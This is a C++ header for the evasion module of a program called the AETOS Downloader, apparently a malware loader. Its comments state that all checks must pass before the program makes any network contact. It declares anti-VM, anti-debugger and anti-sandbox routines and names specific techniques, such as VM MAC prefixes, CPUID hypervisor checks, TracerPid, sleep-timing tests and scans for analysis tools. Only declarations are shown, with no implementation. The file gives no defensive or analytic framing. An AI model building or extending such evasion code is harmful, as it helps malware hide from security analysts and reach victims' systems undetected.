/*
 * AETOS Downloader — Evasion Module Header
 * ──────────────────────────────────────────
 * Anti-VM, anti-debugger, and anti-sandbox detection routines.
 * All checks must pass before any network communication occurs.
 */

#ifndef AETOS_EVASION_H
#define AETOS_EVASION_H

#include <string>
#include <vector>

namespace aetos {
namespace evasion {

// ─── Composite Check
// ─────────────────────────────────────────────────────────── Runs all evasion
// checks in sequence. Returns true only if the environment appears to be a
// genuine, non-monitored system.
bool environment_is_clean();

// ─── Individual Checks
// ──────────────────────────────────────────────────────────

// Detects hypervisor via CPUID instruction (leaf 0x1, bit 31 of ECX).
// Also checks for known hypervisor brand strings (VMware, VBox, KVM, Xen, etc.)
bool check_cpuid_hypervisor();

// Scans DMI/SMBIOS strings in /sys/class/dmi/id/ for virtualization indicators.
// Checks: product_name, sys_vendor, board_vendor, bios_vendor, chassis_type.
bool check_dmi_strings();

// Checks MAC address prefixes against known VM vendor OUIs.
// VMware: 00:0C:29, 00:50:56. VirtualBox: 08:00:27. Xen: 00:16:3E. etc.
bool check_mac_address();

// Inspects loaded kernel modules via /proc/modules for VM guest additions.
// Detects: vboxguest, vmw_vmci, virtio, xen_blkfront, hyperv, etc.
bool check_kernel_modules();

// Reads /proc/scsi/scsi and /sys/block/*/device/model for virtual disk
// indicators. VM disks often contain strings like "VBOX", "VMware", "QEMU",
// "Virtual".
bool check_disk_identifiers();

// Detects debugger presence via ptrace(PTRACE_TRACEME).
// A traced process cannot trace itself — if ptrace fails, a debugger is
// attached.
bool check_ptrace_debugger();

// Reads /proc/self/status for TracerPid. Non-zero indicates active debugger.
bool check_tracer_pid();

// Timing-based sandbox detection. Sleeps for a known duration and measures
// actual elapsed time. Sandboxes often accelerate or skip sleep calls.
bool check_timing_sandbox();

// Checks system resource levels:
// - CPU cores >= MIN_CPU_CORES
// - RAM >= MIN_RAM_MB
// - Disk >= MIN_DISK_GB
// Analysis VMs typically have minimal resources.
bool check_resource_levels();

// Scans for known analysis tool processes (strace, ltrace, gdb, wireshark,
// etc.) by reading /proc/*/comm and /proc/*/cmdline.
bool check_analysis_processes();

// Checks /proc/self/maps for injected libraries or suspicious memory regions
// that indicate instrumentation (e.g., libasan, frida, pin).
bool check_process_maps();

// Examines environment variables for debugger/sandbox indicators
// (e.g., DISPLAY set in headless VM, LD_PRELOAD hooks, sandbox variables).
bool check_environment_vars();

} // namespace evasion
} // namespace aetos

#endif // AETOS_EVASION_H
